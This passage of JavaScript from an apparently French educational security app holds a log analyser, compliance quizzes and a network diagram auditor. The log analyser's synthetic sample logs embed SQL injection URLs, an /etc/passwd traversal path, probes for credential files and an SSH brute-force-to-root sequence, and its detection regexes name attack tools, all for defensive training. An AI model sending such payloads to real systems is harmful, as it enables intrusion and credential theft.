    web: () => { const L = [], ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)', pages = ['/', '/produits', '/panier', '/contact', '/css/site.css', '/js/app.js', '/img/logo.png'];
      const t0 = Date.UTC(2026, 2, 12, 8, 0, 0), fmt = d => { const D = new Date(d), M = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec']; return `${String(D.getUTCDate()).padStart(2, '0')}/${M[D.getUTCMonth()]}/${D.getUTCFullYear()}:${D.toISOString().slice(11, 19)} +0000`; };
      let t = t0, rnd = 7; const r = n => (rnd = (rnd * 1103515245 + 12345) & 0x7fffffff) % n;
      for (let i = 0; i < 40; i++) { t += 9000 + r(30000); L.push(`192.0.2.${10 + r(30)} - - [${fmt(t)}] "GET ${pages[r(pages.length)]} HTTP/1.1" 200 ${1000 + r(9000)} "-" "${ua}"`); }
      const at = '198.51.100.23'; t += 20000; ['/admin', '/wp-login.php', '/.env', '/backup.zip', '/phpmyadmin/', '/.git/config', '/server-status', '/config.php.bak'].forEach(p => { t += 400; L.push(`${at} - - [${fmt(t)}] "GET ${p} HTTP/1.1" 404 196 "-" "Nikto/2.5.0"`); });
      ["/produits?id=1'", "/produits?id=1%20OR%201=1--", "/produits?id=1%20UNION%20SELECT%20username,password%20FROM%20users--", "/telecharger?f=../../../../etc/passwd"].forEach(p => { t += 1500; L.push(`${at} - - [${fmt(t)}] "GET ${p} HTTP/1.1" ${/passwd/.test(p) ? 403 : 500} 512 "-" "sqlmap/1.8"`); });
      for (let i = 0; i < 6; i++) { t += 5000; L.push(`203.0.113.50 - - [${fmt(t)}] "POST /api/commande HTTP/1.1" 503 0 "-" "${ua}"`); }
      return L.join('\n'); },
    ssh: () => { const L = [], t0 = new Date(Date.UTC(2026, 2, 12, 2, 14, 0)); let t = +t0; const f = d => { const D = new Date(d); return `Mar 12 ${D.toISOString().slice(11, 19)}`; };
      L.push(`${f(t)} srv-web-01 sshd[1201]: Accepted publickey for admin.it from 192.0.2.15 port 50211 ssh2`);
      ['root', 'admin', 'test', 'oracle', 'ubuntu', 'deploy', 'root', 'admin', 'git', 'deploy', 'deploy', 'deploy'].forEach((u, i) => { t += 2000; L.push(`${f(t)} srv-web-01 sshd[${1300 + i}]: Failed password for ${['root', 'deploy'].includes(u) ? '' : 'invalid user '}${u} from 203.0.113.99 port ${40000 + i * 7} ssh2`); });
      t += 3000; L.push(`${f(t)} srv-web-01 sshd[1320]: Accepted password for deploy from 203.0.113.99 port 40122 ssh2`);
      t += 9000; L.push(`${f(t)} srv-web-01 sudo:   deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash`);
      t += 60000; L.push(`${f(t)} srv-web-01 sshd[1400]: Accepted publickey for admin.it from 192.0.2.15 port 50330 ssh2`);
      return L.join('\n'); },
  };
  const RX_WEB = /^(\S+) \S+ \S+ \[([^\]]+)\] "(\S+) (\S+)[^"]*" (\d{3}) (\S+)(?: "[^"]*" "([^"]*)")?/;
  const RX_SSH = /^(\w{3}\s+\d+ [\d:]+) (\S+) ([\w-]+)(?:\[\d+\])?: (.*)$/;
  function analyserLogs(txt) {
    const L = txt.split('\n').filter(l => l.trim()).map((l, i) => {
      let m = l.match(RX_WEB); if (m) return { i, brut: l, fmt: 'web', ip: m[1], t: m[2], meth: m[3], url: (() => { try { return decodeURIComponent(m[4]); } catch { return m[4]; } })(), st: +m[5], ua: m[7] || '' };
      m = l.match(RX_SSH); if (m) { const ip = (m[4].match(/from (\d+\.\d+\.\d+\.\d+)/) || [])[1] || ''; return { i, brut: l, fmt: 'sys', t: m[1], hote: m[2], prog: m[3], msg: m[4], ip, ok: /Accepted/.test(m[4]), ko: /Failed password|Invalid user/.test(m[4]), user: (m[4].match(/for (?:invalid user )?(\S+)/) || [])[1] || (m[4].match(/^\s*(\S+) :/) || [])[1] || '' }; }
      return { i, brut: l, fmt: 'brut', ip: (l.match(/\b(\d{1,3}(?:\.\d{1,3}){3})\b/) || [])[1] || '' };
    });
    const D = [], par = k => L.reduce((a, x) => { if (x[k]) a[x[k]] = (a[x[k]] || 0) + 1; return a; }, {});
    const ips = {}; L.forEach(x => { if (x.ip) (ips[x.ip] ||= []).push(x); });
    Object.entries(ips).forEach(([ip, X]) => {
      const ko = X.filter(x => x.ko), ok = X.filter(x => x.ok);
      if (ko.length >= 5) D.push(['🔨 Force brute SSH', 'élevée', ip, `${ko.length} échecs d'authentification`, ko.map(x => x.i)]);
      if (ko.length >= 5 && ok.length) D.push(['🚨 Connexion réussie après force brute', 'critique', ip, `compte « ${ok[0].user} » : compromission probable`, ok.map(x => x.i)]);
      const n404 = X.filter(x => x.st === 404); if (n404.length >= 5) D.push(['🕷️ Scan de répertoires', 'moyenne', ip, `${n404.length} réponses 404`, n404.map(x => x.i)]);
      const sqli = X.filter(x => x.url && /('|%27|union\s+select|\bor\s+1=1|--|sleep\()/i.test(x.url)); if (sqli.length) D.push(['💉 Tentative d\'injection SQL', 'élevée', ip, `${sqli.length} requête(s)`, sqli.map(x => x.i)]);
      const trav = X.filter(x => x.url && /\.\.\/|%2e%2e/i.test(x.url)); if (trav.length) D.push(['📂 Traversée de répertoires', 'élevée', ip, `${trav.length} requête(s)`, trav.map(x => x.i)]);
      const outils = X.filter(x => /sqlmap|nikto|nmap|masscan|gobuster|dirbuster|wpscan/i.test(x.ua || '')); if (outils.length) D.push(['🧰 Outil d\'attaque identifié', 'moyenne', ip, (outils[0].ua.match(/sqlmap|nikto|nmap|masscan|gobuster|dirbuster|wpscan/i) || [])[0], outils.map(x => x.i)]);
    });
    const e5 = L.filter(x => x.st >= 500); if (e5.length >= 5) D.push(['🔥 Erreurs serveur en série', 'moyenne', '', `${e5.length} réponses 5xx`, e5.map(x => x.i)]);
    const sudo = L.filter(x => x.prog === 'sudo' && /COMMAND=\/bin\/(ba)?sh/.test(x.msg || '')); if (sudo.length) D.push(['👑 Shell root via sudo', 'élevée', '', `par ${sudo.map(x => x.user).join(', ')}`, sudo.map(x => x.i)]);
    return { L, D, ips: par('ip'), st: par('st'), urls: par('url') };
  }
  H.view('logs', {
    title: 'Analyseur de logs', icon: 'logs', sub: 'Filtrer et interpréter des journaux', zone: 'Cabinet pro',
    render(v) {
      const K = 'h51-logs', s = lire(K, { txt: ECH_LOGS.web(), f: '', regex: false }), save = () => ecrire(K, s);
      let A = analyserLogs(s.txt), focus = null;
      const top = o => Object.entries(o).sort((a, b) => b[1] - a[1]).slice(0, 6);
      const draw = () => {
        let re = null; try { re = s.regex && s.f ? new RegExp(s.f, 'i') : null; } catch {}
        const vis = A.L.filter(x => (!focus || focus.includes(x.i)) && (!s.f || (re ? re.test(x.brut) : x.brut.toLowerCase().includes(s.f.toLowerCase()))));
        const fmt = A.L.filter(x => x.fmt === 'web').length ? 'Apache / Nginx (combined)' : A.L.filter(x => x.fmt === 'sys').length ? 'syslog / auth.log' : 'texte brut';
        v.innerHTML = tete('Analyseur de logs', 'Colle des journaux (format web combined, auth.log / syslog ou texte brut) ou charge un exemple. L\'analyseur découpe chaque ligne, calcule des statistiques et applique des règles de détection simples. Rien ne quitte ton navigateur.', '#56ccf2') +
          `<div class="card"><div class="row" style="gap:6px;flex-wrap:wrap"><button class="btn" data-ex="web">🌐 Exemple : serveur web</button><button class="btn" data-ex="ssh">🔐 Exemple : auth.log SSH</button><label class="btn">📁 Ouvrir un fichier<input type="file" id="lg-f" hidden></label><span class="hint" style="margin:0">${A.L.length} lignes · format détecté : ${fmt}</span></div><textarea id="lg-txt" rows="5" spellcheck="false">${esc(s.txt)}</textarea><button class="btn primary" id="lg-go">▶ Analyser</button></div>
          <div class="grid2"><div class="card"><h3>🚨 Détections (${A.D.length})</h3>${A.D.map(([n, sev, ip, det, ids], k) => `<button class="lg-d ${focus === ids ? 'on' : ''}" data-d="${k}" style="--c:${{ critique: '#eb5757', élevée: '#f2994a', moyenne: '#f2c94c' }[sev]}"><b>${n}</b><small>${ip ? `<code>${esc(ip)}</code> · ` : ''}${esc(det)} · ${sev}</small></button>`).join('') || '<p class="hint">Rien de suspect selon les règles.</p>'}${focus ? '<button class="btn" id="lg-tout">Afficher toutes les lignes</button>' : ''}</div>
            <div class="card"><h3>📊 Statistiques</h3><h4>Adresses IP</h4>${top(A.ips).map(([ip, n]) => `<div class="ba-dom"><a href="#" data-ip="${esc(ip)}"><code>${esc(ip)}</code></a><div class="meter"><i style="width:${n / A.L.length * 100}%;background:#56ccf2"></i></div><b>${n}</b></div>`).join('') || '<p class="hint">—</p>'}${Object.keys(A.st).length ? `<h4>Codes HTTP</h4><p>${top(A.st).map(([c, n]) => `<span class="tag" style="background:${c >= 500 ? '#eb575733' : c >= 400 ? '#f2994a33' : '#6fcf7f33'}">${c} × ${n}</span>`).join(' ')}</p>` : ''}</div></div>
          <div class="card"><div class="row" style="gap:6px"><input id="lg-q" placeholder="🔎 filtrer (texte${s.regex ? ' ou expression régulière' : ''})" value="${esc(s.f)}" style="flex:1"><label class="row" style="gap:4px;margin:0"><input type="checkbox" id="lg-re" ${s.regex ? 'checked' : ''}> regex</label><span class="hint" style="margin:0">${vis.length} ligne(s)</span><button class="btn" id="lg-dl">⬇ Export</button></div>
            <div class="lg-lignes">${vis.slice(0, 400).map(x => `<div class="lg-l ${A.D.some(d => d[4].includes(x.i)) ? 'alerte' : ''}"><span>${x.i + 1}</span><code>${esc(x.brut)}</code></div>`).join('')}</div></div>`;
        H.$$('[data-ex]', v).forEach(b => b.onclick = () => { s.txt = ECH_LOGS[b.dataset.ex](); s.f = ''; focus = null; save(); A = analyserLogs(s.txt); draw(); });
        H.$('#lg-f', v).onchange = async e => { const f = e.target.files[0]; if (!f) return; s.txt = (await f.text()).slice(0, 300000); save(); A = analyserLogs(s.txt); focus = null; draw(); };
        H.$('#lg-go', v).onclick = () => { s.txt = H.$('#lg-txt', v).value; save(); A = analyserLogs(s.txt); focus = null; log(`Analyse de logs : ${A.L.length} lignes, ${A.D.length} détection(s)`); if (A.D.some(d => d[1] === 'critique')) earn('lecteur-logs'); draw(); };
        H.$$('[data-d]', v).forEach(b => b.onclick = () => { const ids = A.D[+b.dataset.d][4]; focus = focus === ids ? null : ids; if (A.D[+b.dataset.d][1] === 'critique') earn('lecteur-logs'); draw(); });
        const tt = H.$('#lg-tout', v); if (tt) tt.onclick = () => { focus = null; draw(); };
        H.$$('[data-ip]', v).forEach(a => a.onclick = e => { e.preventDefault(); s.f = a.dataset.ip; s.regex = false; focus = null; save(); draw(); });
        const q = H.$('#lg-q', v); q.oninput = () => { s.f = q.value; save(); clearTimeout(q._t); q._t = setTimeout(() => { draw(); const n = H.$('#lg-q', v); n.focus(); n.setSelectionRange(n.value.length, n.value.length); }, 300); };
        H.$('#lg-re', v).onchange = e => { s.regex = e.target.checked; save(); draw(); };
        H.$('#lg-dl', v).onclick = () => telecharger('logs-filtres.log', vis.map(x => x.brut).join('\n'), 'text/plain');
      };
      draw();
    },
  });

  /* ======================= 45. LABORATOIRE CONFORMITÉ ======================= */
  const ISO = [['Politiques de sécurité de l\'information', 'org', '5.1'], ['Renseignement sur les menaces', 'org', '5.7'], ['Sécurité de l\'information dans l\'utilisation des services en nuage', 'org', '5.23'], ['Sensibilisation, enseignement et formation', 'hum', '6.3'], ['Engagements de confidentialité ou de non-divulgation', 'hum', '6.6'], ['Travail à distance', 'hum', '6.7'], ['Périmètres de sécurité physique', 'phy', '7.1'], ['Surveillance de la sécurité physique', 'phy', '7.4'], ['Bureau propre et écran vide', 'phy', '7.7'], ['Gestion des configurations', 'tec', '8.9'], ['Sauvegarde des informations', 'tec', '8.13'], ['Filtrage web', 'tec', '8.23']];
  const ISO_TH = { org: '🏢 Organisationnelles (5)', hum: '🧑 Liées aux personnes (6)', phy: '🚪 Physiques (7)', tec: '💻 Technologiques (8)' };
  const NIST = [['Définir les rôles et la stratégie de gestion du risque cyber', 'GV'], ['Gérer les risques liés aux fournisseurs', 'GV'], ['Tenir l\'inventaire du matériel et des logiciels', 'ID'], ['Évaluer les risques et les vulnérabilités', 'ID'], ['Activer l\'authentification multifacteur', 'PR'], ['Former les utilisateurs', 'PR'], ['Surveiller les journaux pour repérer des anomalies', 'DE'], ['Analyser et contenir un incident', 'RS'], ['Informer les parties prenantes pendant l\'incident', 'RS'], ['Restaurer les systèmes depuis les sauvegardes', 'RC']];
  const NIST_F = { GV: '🧭 Gouverner (Govern)', ID: '🔎 Identifier (Identify)', PR: '🛡️ Protéger (Protect)', DE: '📡 Détecter (Detect)', RS: '🚒 Répondre (Respond)', RC: '♻️ Rétablir (Recover)' };
  const RGPD = [
    ['Sous quel délai faut-il notifier une violation de données personnelles à la CNIL ?', ['72 heures après en avoir pris connaissance', '24 heures', '7 jours', '1 mois'], 0, 'Article 33 : 72 heures au plus tard, sauf si la violation ne présente pas de risque pour les personnes.'],
    ['Combien de bases légales de traitement l\'article 6 prévoit-il ?', ['6', '3', '4', '8'], 0, 'Consentement, contrat, obligation légale, intérêts vitaux, mission d\'intérêt public, intérêt légitime.'],
    ['Quand une analyse d\'impact (AIPD) est-elle obligatoire ?', ['Quand le traitement est susceptible d\'engendrer un risque élevé pour les personnes', 'Pour tout traitement', 'Seulement pour les entreprises de plus de 250 salariés', 'Jamais, elle est facultative'], 0, 'Article 35 : risque élevé (profilage, données sensibles à grande échelle, surveillance systématique…).'],
    ['Quel est le plafond des amendes les plus lourdes ?', ['20 M€ ou 4 % du chiffre d\'affaires annuel mondial, le montant le plus élevé', '1 M€', '10 % du chiffre d\'affaires', '5 M€ ou 2 %'], 0, 'Article 83 : 20 M€ ou 4 % ; un niveau inférieur à 10 M€ ou 2 % existe pour d\'autres manquements.'],
    ['Une adresse IP est-elle une donnée personnelle ?', ['Oui, elle peut permettre d\'identifier une personne indirectement', 'Non, c\'est une donnée technique', 'Seulement une IPv6', 'Seulement si elle est publique'], 0, 'Une donnée qui permet d\'identifier une personne, même indirectement, est personnelle.'],
    ['Quel délai pour répondre à une demande d\'accès d\'une personne ?', ['1 mois, prolongeable de 2 mois si nécessaire', '72 heures', '15 jours', '6 mois'], 0, 'Article 12 : un mois, prolongeable de deux mois compte tenu de la complexité.'],
    ['Quel article prévoit le registre des activités de traitement ?', ['Article 30', 'Article 5', 'Article 17', 'Article 99'], 0, 'L\'article 30 impose de tenir un registre des traitements.'],
    ['Quel droit l\'article 17 consacre-t-il ?', ['Le droit à l\'effacement (droit à l\'oubli)', 'Le droit à la portabilité', 'Le droit d\'opposition', 'Le droit d\'accès'], 0, 'Article 17 : effacement. La portabilité est à l\'article 20, l\'accès à l\'article 15.'],
  ];
  const MATUR = [['Inventaire des actifs à jour', 'ID'], ['Analyse de risques annuelle', 'ID'], ['MFA sur les accès distants et l\'administration', 'PR'], ['Correctifs appliqués sous 30 jours', 'PR'], ['Sauvegardes hors ligne testées', 'RC'], ['Journaux centralisés et surveillés', 'DE'], ['Procédure de réponse à incident écrite', 'RS'], ['Sensibilisation annuelle des utilisateurs', 'PR'], ['Registre RGPD des traitements', 'GV'], ['Politique de sécurité validée par la direction', 'GV'], ['Revue des accès trimestrielle', 'PR'], ['Plan de continuité testé', 'RC']];
  const melange = (a, g) => a.map((x, i) => [x, ((i + 1) * 2654435761 + g) % 997]).sort((p, q) => p[1] - q[1]).map(p => p[0]);
  H.view('conformite', {
    title: 'Laboratoire conformité', icon: 'conformite', sub: 'Exercices ISO 27001, NIST et RGPD', zone: 'Cabinet pro',
    render(v) {
      const K = 'h51-conformite', s = lire(K, { onglet: 'iso', iso: {}, nist: {}, rgpd: {}, mat: {}, fini: {} }), save = () => ecrire(K, s);
      const draw = msg => {
        const o = s.onglet;
        const classer = (items, cats, cle) => `<div class="cf-cl">${melange(items, cle.length).map(([t, c]) => { const i = items.findIndex(x => x[0] === t), rep = s[cle][i], ok = rep && rep === c; return `<div class="cf-it ${rep ? (ok ? 'ok' : 'ko') : ''}"><span>${esc(t)}${cle === 'iso' && rep ? ` <small>(${items[i][2]})</small>` : ''}</span><select data-cl="${cle}:${i}"><option value="">— classer —</option>${Object.entries(cats).map(([k, n]) => `<option value="${k}" ${rep === k ? 'selected' : ''}>${n}</option>`).join('')}</select></div>`; }).join('')}</div>`;
        const score = (items, cle) => items.filter((x, i) => s[cle][i] === x[1]).length;
        const tabs = [['iso', '📘 ISO 27001'], ['nist', '🇺🇸 NIST CSF 2.0'], ['rgpd', '🇪🇺 RGPD'], ['mat', '📈 Auto-évaluation']];
        v.innerHTML = tete('Laboratoire conformité', 'Les référentiels qu\'on retrouve partout en entreprise, par la pratique : classer les mesures de l\'ISO 27001:2022, ranger des activités dans les six fonctions du NIST CSF 2.0, répondre à des questions sur le RGPD, puis évaluer la maturité d\'une organisation. 10 € par bonne réponse, la première fois.', '#bb6bd9') + bulle(msg) +
          `<div class="tabs">${tabs.map(([k, n]) => `<button class="tab ${o === k ? 'active' : ''}" data-o="${k}">${n}</button>`).join('')}</div>` +
          (o === 'iso' ? `<div class="card"><p>L'annexe A de l'ISO/IEC 27001:2022 regroupe 93 mesures en quatre thèmes : 37 organisationnelles, 8 liées aux personnes, 14 physiques et 34 technologiques. Range ces 12 mesures dans le bon thème.</p>${classer(ISO, ISO_TH, 'iso')}<p><b>${score(ISO, 'iso')}/${ISO.length}</b> bien classées.</p></div>`
            : o === 'nist' ? `<div class="card"><p>Le NIST Cybersecurity Framework 2.0 (2024) organise la cybersécurité en six fonctions ; « Gouverner » est la nouveauté de la version 2.0. Range chaque activité.</p>${classer(NIST, NIST_F, 'nist')}<p><b>${score(NIST, 'nist')}/${NIST.length}</b> bien classées.</p></div>`
              : o === 'rgpd' ? `<div class="card">${RGPD.map(([q, ch, b, ex], i) => { const r = s.rgpd[i]; return `<div class="cf-q"><b>${i + 1}. ${q}</b><div class="cf-ch">${melange(ch.map((c, j) => [c, j]), i + 3).map(([c, j]) => `<button class="btn ${r != null ? (j === b ? 'bon' : r === j ? 'faux' : '') : ''}" data-q="${i}:${j}" ${r != null ? 'disabled' : ''}>${esc(c)}</button>`).join('')}</div>${r != null ? `<p class="hint">${r === b ? '✔' : '✘'} ${ex}</p>` : ''}</div>`; }).join('')}<p><b>${RGPD.filter((q, i) => s.rgpd[i] === q[2]).length}/${RGPD.length}</b> bonnes réponses. <button class="btn" id="cf-rz">Recommencer</button></p></div>`
                : (() => { const par = {}; MATUR.forEach(([, f], i) => { (par[f] ||= []).push(+(s.mat[i] || 0)); }); const glob = Math.round(MATUR.reduce((a, _, i) => a + +(s.mat[i] || 0), 0) / (MATUR.length * 3) * 100);
                  return `<div class="grid2"><div class="card"><p>Note chaque mesure pour une organisation (la tienne, ton école ou une entreprise imaginaire) : 0 absent, 1 partiel, 2 en place, 3 en place et contrôlé.</p>${MATUR.map(([n, f], i) => `<div class="cf-m"><span>${esc(n)} <small class="hint" style="margin:0">${f}</small></span><div>${[0, 1, 2, 3].map(x => `<button class="cv-o ${+(s.mat[i] || 0) === x ? 'on' : ''}" data-m="${i}:${x}">${x}</button>`).join('')}</div></div>`).join('')}</div>
                    <div class="card"><h3>Maturité globale : ${glob} %</h3>${Object.entries(NIST_F).map(([f, n]) => { const L = par[f] || [], p = L.length ? Math.round(L.reduce((a, x) => a + x, 0) / (L.length * 3) * 100) : null; return p == null ? '' : `<div class="ba-dom"><span>${n}</span><div class="meter"><i style="width:${p}%;background:${p < 40 ? '#eb5757' : p < 70 ? '#f2994a' : '#6fcf7f'}"></i></div><b>${p} %</b></div>`; }).join('')}
                    <h4>Priorités</h4><ol>${MATUR.map((m, i) => [m, +(s.mat[i] || 0)]).filter(x => x[1] < 2).sort((a, b) => a[1] - b[1]).slice(0, 5).map(([m]) => `<li>${esc(m[0])}</li>`).join('') || '<li>Rien d\'urgent : maintiens le niveau.</li>'}</ol></div></div>`; })());
        H.$$('[data-o]', v).forEach(b => b.onclick = () => { s.onglet = b.dataset.o; save(); draw(); });
        H.$$('[data-cl]', v).forEach(sel => sel.onchange = () => { const [c, i] = sel.dataset.cl.split(':'), items = c === 'iso' ? ISO : NIST; s[c][i] = sel.value; save(); let m = null; if (sel.value === items[+i][1] && gagner(`cf-${c}-${i}`, 10)) m = ['ok', '✔ Bien classé : +10 €']; else if (sel.value && sel.value !== items[+i][1]) m = ['ko', '✘ Pas ce thème-là. Réessaie.']; if (score(items, c) === items.length) { earn(c === 'iso' ? 'iso-27001' : 'nist-csf'); log(`Conformité : exercice ${c.toUpperCase()} réussi`); } draw(m); });
        H.$$('[data-q]', v).forEach(b => b.onclick = () => { const [i, j] = b.dataset.q.split(':').map(Number); s.rgpd[i] = j; save(); let m = null; if (j === RGPD[i][2] && gagner(`cf-rgpd-${i}`, 10)) m = ['ok', '✔ Bonne réponse : +10 €']; if (RGPD.every((q, k) => s.rgpd[k] === q[2])) { earn('dpo-junior'); log('Conformité : quiz RGPD sans faute'); } draw(m); });
        const rz = H.$('#cf-rz', v); if (rz) rz.onclick = () => { s.rgpd = {}; save(); draw(); };
        H.$$('[data-m]', v).forEach(b => b.onclick = () => { const [i, x] = b.dataset.m.split(':'); s.mat[i] = +x; save(); if (Object.keys(s.mat).length === MATUR.length) earn('auditeur-maturite'); draw(); });
      };
      draw();
    },
  });

  /* ======================= 46. DIAGRAMMES RÉSEAU ======================= */
  const NT = { internet: ['🌐', 'Internet'], routeur: ['📡', 'Routeur'], parefeu: ['🧱', 'Pare-feu'], waf: ['🛡️', 'WAF'], switch: ['🔀', 'Switch'], serveur: ['🖥️', 'Serveur'], bdd: ['🗄️', 'Base de données'], poste: ['💻', 'Poste'], wifi: ['📶', 'Borne Wi-Fi'], cloud: ['☁️', 'Cloud'], imprimante: ['🖨️', 'Imprimante'], iot: ['📟', 'Objet connecté'] };
  const DMOD = {
    pme: { zones: [{ id: 'z1', x: 250, y: 20, w: 230, h: 150, n: 'DMZ', c: '#f2994a' }, { id: 'z2', x: 250, y: 200, w: 420, h: 190, n: 'LAN', c: '#56ccf2' }], noeuds: [{ id: 'a', t: 'internet', x: 60, y: 200, n: 'Internet' }, { id: 'b', t: 'parefeu', x: 170, y: 200, n: 'Pare-feu' }, { id: 'c', t: 'waf', x: 300, y: 90, n: 'WAF' }, { id: 'd', t: 'serveur', x: 420, y: 90, n: 'Serveur web' }, { id: 'e', t: 'switch', x: 320, y: 290, n: 'Switch' }, { id: 'f', t: 'poste', x: 450, y: 250, n: 'Postes' }, { id: 'g', t: 'bdd', x: 450, y: 340, n: 'Base clients' }, { id: 'h', t: 'serveur', x: 600, y: 300, n: 'Annuaire' }], liens: [['a', 'b'], ['b', 'c'], ['c', 'd'], ['b', 'e'], ['e', 'f'], ['e', 'g'], ['e', 'h'], ['d', 'g']] },
    plat: { zones: [], noeuds: [{ id: 'a', t: 'internet', x: 60, y: 180, n: 'Internet' }, { id: 'b', t: 'routeur', x: 180, y: 180, n: 'Box' }, { id: 'c', t: 'switch', x: 320, y: 180, n: 'Switch' }, { id: 'd', t: 'serveur', x: 470, y: 80, n: 'Serveur web' }, { id: 'e', t: 'bdd', x: 470, y: 180, n: 'Base clients' }, { id: 'f', t: 'poste', x: 470, y: 280, n: 'Postes' }, { id: 'g', t: 'iot', x: 320, y: 320, n: 'Caméras' }], liens: [['a', 'b'], ['b', 'c'], ['c', 'd'], ['c', 'e'], ['c', 'f'], ['c', 'g']] },
  };
  function auditDiag(d) {
    const R = [], N = d.noeuds, adj = {}; d.liens.forEach(([a, b]) => { (adj[a] ||= []).push(b); (adj[b] ||= []).push(a); });
    const inet = N.filter(n => n.t === 'internet');
    if (!inet.length) return [['info', 'Ajoute un nœud Internet pour que l\'audit vérifie l\'exposition.']];
    if (!N.some(n => n.t === 'parefeu')) R.push(['ko', 'Aucun pare-feu sur le schéma.']);
    const vu = new Set(inet.map(n => n.id)), file = inet.map(n => n.id);
    while (file.length) { const x = file.shift(); (adj[x] || []).forEach(y => { const n = N.find(k => k.id === y); if (!n || vu.has(y)) return; vu.add(y); if (!['parefeu', 'waf'].includes(n.t)) file.push(y); }); }
    N.filter(n => vu.has(n.id) && ['bdd', 'poste', 'serveur', 'imprimante', 'iot'].includes(n.t)).forEach(n => R.push([n.t === 'bdd' || n.t === 'poste' ? 'ko' : 'warn', `${NT[n.t][1]} « ${n.n} » joignable depuis Internet sans passer par un pare-feu ou un WAF.`]));
    const zoneDe = n => (d.zones || []).find(z => n.x >= z.x && n.x <= z.x + z.w && n.y >= z.y && n.y <= z.y + z.h);
    d.liens.forEach(([a, b]) => { const A = N.find(n => n.id === a), B = N.find(n => n.id === b); if (!A || !B) return; const za = zoneDe(A), zb = zoneDe(B); if (za && zb && za !== zb && ![A.t, B.t].some(t => t === 'parefeu')) R.push(['warn', `Lien direct entre les zones ${za.n} et ${zb.n} (${A.n} ↔ ${B.n}) sans pare-feu.`]); });
    if (N.some(n => n.t === 'iot') && !(d.zones || []).length) R.push(['warn', 'Des objets connectés partagent le réseau des postes : isole-les dans un VLAN.']);
    return R.length ? R : [['ok', '✔ Aucun problème évident : les éléments internes sont protégés par un pare-feu.']];
  }
  H.view('diagramme', {
    title: 'Diagrammes réseau', icon: 'diagramme', sub: 'Dessiner des architectures informatiques', zone: 'Cabinet pro',
    render(v) {
      const K = 'h51-diagramme', d = lire(K, structuredClone(DMOD.pme)), save = () => ecrire(K, d);
      d.zones ||= []; let sel = null, lienDe = null, mode = 'deplacer';
      const W = 760, Hh = 440;
      const svg = () => `<svg id="dg-svg" viewBox="0 0 ${W} ${Hh}" xmlns="http://www.w3.org/2000/svg" font-family="system-ui,sans-serif"><rect width="${W}" height="${Hh}" fill="#0f1419"/><defs><pattern id="dg-g" width="20" height="20" patternUnits="userSpaceOnUse"><path d="M20 0H0V20" fill="none" stroke="#1c2530" stroke-width="1"/></pattern></defs><rect width="${W}" height="${Hh}" fill="url(#dg-g)"/>
        ${d.zones.map(z => `<g data-z="${z.id}" class="dg-zone ${sel === z.id ? 'sel' : ''}"><rect x="${z.x}" y="${z.y}" width="${z.w}" height="${z.h}" rx="10" fill="${z.c}14" stroke="${z.c}" stroke-dasharray="6 4"/><text x="${z.x + 10}" y="${z.y + 18}" fill="${z.c}" font-size="13" font-weight="700">${esc(z.n)}</text>${sel === z.id ? `<rect data-rz="${z.id}" x="${z.x + z.w - 9}" y="${z.y + z.h - 9}" width="14" height="14" fill="${z.c}" style="cursor:nwse-resize"/>` : ''}</g>`).join('')}
        ${d.liens.map(([a, b], i) => { const A = d.noeuds.find(n => n.id === a), B = d.noeuds.find(n => n.id === b); return A && B ? `<line data-l="${i}" x1="${A.x}" y1="${A.y}" x2="${B.x}" y2="${B.y}" stroke="${sel === 'l' + i ? '#f2c94c' : '#6b7c8f'}" stroke-width="${sel === 'l' + i ? 4 : 2.5}"/>` : ''; }).join('')}
        ${d.noeuds.map(n => `<g data-n="${n.id}" class="dg-n" transform="translate(${n.x},${n.y})"><circle r="24" fill="#161d25" stroke="${sel === n.id ? '#f2c94c' : lienDe === n.id ? '#2bb3a3' : '#3a4756'}" stroke-width="${sel === n.id || lienDe === n.id ? 3 : 2}"/><text y="8" text-anchor="middle" font-size="22">${NT[n.t]?.[0] || '❔'}</text><text y="40" text-anchor="middle" fill="#e6edf3" font-size="12">${esc(n.n)}</text></g>`).join('')}</svg>`;
      const draw = () => {
        const it = d.noeuds.find(n => n.id === sel) || d.zones.find(z => z.id === sel), lien = /^l\d+$/.test(sel || '') ? d.liens[+sel.slice(1)] : null;
        v.innerHTML = tete('Diagrammes réseau', 'Dessine une architecture : ajoute des équipements, relie-les, regroupe-les en zones (DMZ, LAN, administration). Atlas vérifie ensuite si des éléments internes sont joignables depuis Internet sans pare-feu. Export en SVG ou PNG.', '#56ccf2') +
          `<div class="card row" style="gap:6px;flex-wrap:wrap"><div class="tabs" style="margin:0;border:0">${[['deplacer', '✋ Déplacer'], ['lier', '🔗 Relier']].map(([k, n]) => `<button class="tab ${mode === k ? 'active' : ''}" data-mo="${k}">${n}</button>`).join('')}</div><select id="dg-add"><option value="">➕ Équipement…</option>${Object.entries(NT).map(([k, [e, n]]) => `<option value="${k}">${e} ${n}</option>`).join('')}</select><button class="btn" id="dg-zone">▭ Zone</button><select id="dg-mod"><option value="">📄 Modèle…</option><option value="pme">PME avec DMZ</option><option value="plat">Réseau plat (à corriger)</option></select><button class="btn" id="dg-vider">🧹 Vider</button><button class="btn" id="dg-svgdl">⬇ SVG</button><button class="btn" id="dg-png">⬇ PNG</button></div>
          <div class="dg-wrap"><div class="dg-zone-svg">${svg()}</div><div class="card dg-prop">${it ? `<h3>${d.noeuds.includes(it) ? NT[it.t][0] + ' ' + NT[it.t][1] : '▭ Zone'}</h3><label class="pro-f"><span>Nom</span><input id="dg-nom" value="${esc(it.n)}"></label>${d.zones.includes(it) ? `<label class="pro-f"><span>Couleur</span><input type="color" id="dg-col" value="${it.c}"></label>` : ''}<button class="btn" id="dg-sup">🗑️ Supprimer</button>` : lien ? `<h3>🔗 Lien</h3><button class="btn" id="dg-sup">🗑️ Supprimer le lien</button>` : `<p class="hint">${mode === 'lier' ? 'Clique sur un équipement, puis sur un second pour les relier.' : 'Glisse les éléments. Clique sur un élément pour le renommer ou le supprimer.'}</p>`}
            <h3>◉ Audit d'Atlas</h3><div id="dg-audit">${auditDiag(d).map(([c, t]) => `<div class="rp-bulle rpb-${c === 'warn' ? 'ko' : c}">${c === 'warn' ? '⚠️ ' : c === 'ko' ? '🚨 ' : ''}${esc(t)}</div>`).join('')}</div></div></div>`;
        const S = H.$('.dg-zone-svg', v), pt = e => { const r = H.$('#dg-svg', v).getBoundingClientRect(); return [(e.clientX - r.left) / r.width * W, (e.clientY - r.top) / r.height * Hh]; };
        let drag = null;
        S.onpointerdown = e => {
